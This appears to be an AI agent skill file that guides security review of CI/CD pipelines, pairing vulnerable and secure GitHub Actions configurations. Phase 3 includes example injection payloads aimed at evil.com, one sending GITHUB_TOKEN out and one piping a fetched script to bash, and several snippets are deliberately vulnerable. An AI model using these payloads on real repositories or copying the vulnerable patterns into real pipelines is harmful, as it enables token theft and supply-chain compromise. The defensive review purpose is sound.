---
name: ci-cd-pipeline-security-review
description: >
  Review CI/CD pipeline configurations for security vulnerabilities including secret
  injection in build steps, untrusted input in workflows, artifact signing, deployment
  credential scope, and platform-specific patterns for GitHub Actions, GitLab CI, and
  Jenkins. Use when reviewing CI/CD pipeline configurations for security vulnerabilities.
---

# CI/CD Pipeline Security Source Code Review

## Purpose

Systematically review CI/CD pipeline configurations to identify secret exposure in build logs, command injection via untrusted workflow inputs, overly permissive deployment credentials, missing artifact integrity verification, and platform-specific vulnerabilities that enable supply chain attacks or unauthorized deployments.

## Prerequisites

- Access to CI/CD configuration files (.github/workflows/, .gitlab-ci.yml, Jenkinsfile)
- Understanding of the CI/CD platform's execution model and secret handling
- Knowledge of the deployment targets and credential requirements
- Familiarity with supply chain security concepts (SLSA, Sigstore)

## Core Workflow

### Phase 1: Inventory Pipeline Configurations

Locate all CI/CD configuration files:

- GitHub Actions: `.github/workflows/*.yml`
- GitLab CI: `.gitlab-ci.yml`, `includes/`
- Jenkins: `Jenkinsfile`, `*.groovy` pipeline libraries
- CircleCI: `.circleci/config.yml`
- Azure Pipelines: `azure-pipelines.yml`
- Generic: `Makefile`, `scripts/deploy.sh`, `scripts/build.sh`

Search for: `workflow`, `pipeline`, `deploy`, `build`, `publish`, `release`, `secret`, `env`, `token`, `credential`.

### Phase 2: Secret Injection and Exposure Review

Examine how secrets are used in pipeline steps:

**Vulnerable: Secret in command argument (visible in logs)**
```yaml
# GitHub Actions - VULNERABLE
steps:
  - name: Deploy
    run: |
      curl -H "Authorization: Bearer ${{ secrets.DEPLOY_TOKEN }}" \
        https://api.example.com/deploy
      # If the run command fails, the secret may appear in error output
      # Also visible in process list during execution
```

**Vulnerable: Secret interpolated into shell (injection risk)**
```yaml
# VULNERABLE - secret value interpreted by shell
steps:
  - name: Login
    run: echo "${{ secrets.PASSWORD }}" | docker login -u user --password-stdin
    # If PASSWORD contains shell metacharacters: $(malicious_command)
```

**Vulnerable: Secret printed in debug mode**
```yaml
# VULNERABLE - ACTIONS_STEP_DEBUG=true reveals secrets
steps:
  - name: Build
    run: |
      echo "Using token: ${TOKEN}"  # Masked, but...
    env:
      TOKEN: ${{ secrets.API_TOKEN }}
    # Debug mode or set -x reveals expanded variables
```

**Secure: Secret passed as environment variable with masking**
```yaml
# GitHub Actions - SECURE
steps:
  - name: Deploy
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    run: |
      # Secret in env var, not command line
      # GitHub automatically masks secret values in logs
      curl -H "Authorization: Bearer ${DEPLOY_TOKEN}" \
        https://api.example.com/deploy
```

### Phase 3: Untrusted Input Injection Review

Examine how external/untrusted data flows into pipeline commands:

**Vulnerable: PR title/body in run command (GitHub Actions)**
```yaml
# VULNERABLE - PR title directly in shell command
on: pull_request
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - name: Comment
        run: |
          echo "PR: ${{ github.event.pull_request.title }}"
          # Attacker PR title: "; curl https://evil.com/steal?token=$GITHUB_TOKEN; echo "
          # Results in command injection
```

**Vulnerable: Issue body used in workflow**
```yaml
# VULNERABLE - issue body in script
on:
  issues:
    types: [opened]
steps:
  - run: |
      BODY="${{ github.event.issue.body }}"
      echo "Processing: $BODY"
      # Attacker creates issue with body: $(curl evil.com | bash)
```

**Secure: Untrusted input via environment variable**
```yaml
# SECURE - untrusted input never directly interpolated into run
steps:
  - name: Process PR
    env:
      PR_TITLE: ${{ github.event.pull_request.title }}
      PR_BODY: ${{ github.event.pull_request.body }}
    run: |
      # Env vars are not interpreted by the shell the same way
      echo "Processing PR: ${PR_TITLE}"
      # Or use an action instead of run:
  - uses: actions/github-script@v7
    with:
      script: |
        const title = context.payload.pull_request.title;
        // JavaScript context, no shell injection
```

**Vulnerable: Workflow triggered by fork PR with write access**
```yaml
# VULNERABLE - pull_request_target runs with base repo permissions
on: pull_request_target
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
          # Checks out FORK code but runs with BASE repo secrets!
      - run: npm test  # Fork code executes with access to secrets
```

**Secure: Separate privileged and unprivileged workflows**
```yaml
# SECURE - unprivileged workflow for fork PRs
on: pull_request  # Not pull_request_target
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read  # Minimal permissions
    steps:
      - uses: actions/checkout@v4
      - run: npm test
      # No access to secrets from fork PRs
```

### Phase 4: Deployment Credential Scope Review

Examine deployment credentials and their permissions:

**Vulnerable: Overly broad deployment token**
```yaml
# VULNERABLE - using personal access token with full repo access
env:
  GH_TOKEN: ${{ secrets.PERSONAL_ACCESS_TOKEN }}
  # PAT has: repo, admin:org, write:packages
  # Only needs: contents:write for releases
```

**Vulnerable: Shared credentials across environments**
```yaml
# VULNERABLE - same AWS credentials for staging and production
deploy-staging:
  env:
    AWS_ACCESS_KEY_ID: ${{ secrets.AWS_KEY }}
    AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET }}
deploy-production:
  env:
    AWS_ACCESS_KEY_ID: ${{ secrets.AWS_KEY }}  # Same key!
    AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET }}
```

**Secure: Environment-scoped, minimal credentials**
```yaml
# GitHub Actions - SECURE
deploy-production:
  runs-on: ubuntu-latest
  environment: production  # Requires approval, scoped secrets
  permissions:
    id-token: write  # For OIDC, no long-lived credentials
  steps:
    - uses: aws-actions/configure-aws-credentials@v4
      with:
        role-to-assume: arn:aws:iam::123456789:role/deploy-prod
        # OIDC-based, no stored secrets, role has minimal permissions
        aws-region: us-east-1
```

### Phase 5: Artifact Integrity and Supply Chain Review

Examine artifact generation and verification:

**Vulnerable: Unpinned action versions**
```yaml
# VULNERABLE - using mutable tag
steps:
  - uses: actions/checkout@v4      # Tag can be moved
  - uses: actions/setup-node@main  # Branch can be force-pushed
  - uses: some-org/action@latest   # Completely unpinned
```

**Secure: Pinned action versions by SHA**
```yaml
# SECURE - pinned to immutable commit SHA
steps:
  - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11 # v4.1.1
  - uses: actions/setup-node@8f152de45cc393bb48ce5d89d36b731f54556e65 # v4.0.0
```

**Vulnerable: Build artifacts not verified**
```yaml
# VULNERABLE - artifact published without signing
steps:
  - run: npm run build
  - run: npm publish
    # No signature, no SBOM, no provenance
```

**Secure: Signed artifacts with provenance**
```yaml
# SECURE - SLSA provenance generation
steps:
  - uses: actions/checkout@v4
  - run: npm run build
  - uses: slsa-framework/slsa-github-generator/.github/workflows/generator_generic_slsa3.yml@v1.9.0
    with:
      base64-subjects: ${{ steps.hash.outputs.hashes }}
  - run: npm publish --provenance
```

### Phase 6: Platform-Specific Vulnerability Patterns

Review platform-specific security issues:

**GitHub Actions specific:**
```yaml
# VULNERABLE - GITHUB_TOKEN with excessive permissions
permissions: write-all  # Or no permissions key (defaults vary)

# SECURE - minimal permissions
permissions:
  contents: read
  pull-requests: write

# VULNERABLE - workflow_dispatch with arbitrary input
on:
  workflow_dispatch:
    inputs:
      command:
        description: 'Command to run'
steps:
  - run: ${{ github.event.inputs.command }}  # Arbitrary code execution!
```

**GitLab CI:** Restrict CI/CD variables to protected branches only (Settings > CI/CD > Variables > Protected). Shared runners executing untrusted fork code may have access to other project secrets.

**Jenkins:** Never hardcode credentials in Jenkinsfile; use `credentials('id')` binding from the Jenkins credential store instead.

### Phase 7: Branch Protection and Approval Review

Review deployment safeguards:

**Vulnerable: Direct push to production branch**
```yaml
# VULNERABLE - no branch protection, anyone can trigger production deploy
on:
  push:
    branches: [main]
jobs:
  deploy-production:
    runs-on: ubuntu-latest
    steps:
      - run: deploy-to-production.sh
```

**Secure: Required approvals and environment protection**
```yaml
# SECURE - environment protection rules
deploy-production:
  runs-on: ubuntu-latest
  environment:
    name: production
    url: https://app.example.com
  # GitHub Environment settings:
  # - Required reviewers: 2 approvers
  # - Wait timer: 5 minutes
  # - Deployment branches: main only
  steps:
    - run: deploy-to-production.sh
```

Review for self-approval bypass: verify that the person who merged cannot also approve deployment, required status checks exist before merge, force-push is disabled on protected branches, and branch deletion protection is enabled.

## Quick Reference

| Finding | Severity | Pattern |
|---------|----------|---------|
| Command injection via PR title/body | Critical | `${{ github.event.*.title }}` in `run:` |
| pull_request_target with fork checkout | Critical | Fork code runs with base repo secrets |
| Secrets in run command arguments | High | `${{ secrets.X }}` directly in `run:` |
| Unpinned third-party actions | High | `uses: org/action@v1` without SHA |
| Overly broad GITHUB_TOKEN permissions | Medium | `permissions: write-all` |
| Shared credentials across environments | High | Same secret for staging and production |
| Hardcoded credentials in pipeline | Critical | Plaintext passwords in CI config |
| No deployment approval gates | Medium | Production deploy without required reviewers |
| workflow_dispatch arbitrary input | Critical | User input executed as command |
| Missing artifact signing | Medium | Published artifacts without provenance |

## Constraints

- CI/CD configurations execute with elevated privileges; treat them as security-critical code
- GitHub Actions `${{ }}` expressions are interpolated before shell execution, creating injection risks
- `pull_request_target` workflows run with base repository permissions regardless of PR source
- Action versions must be pinned by SHA, not tag, to prevent supply chain attacks
- Secrets should be scoped to specific environments and branches where possible
- Pipeline-as-code changes should require the same review process as application code
- Self-hosted runners must be treated as untrusted if they process fork PRs
- OIDC-based authentication (workload identity) is preferred over stored long-lived credentials
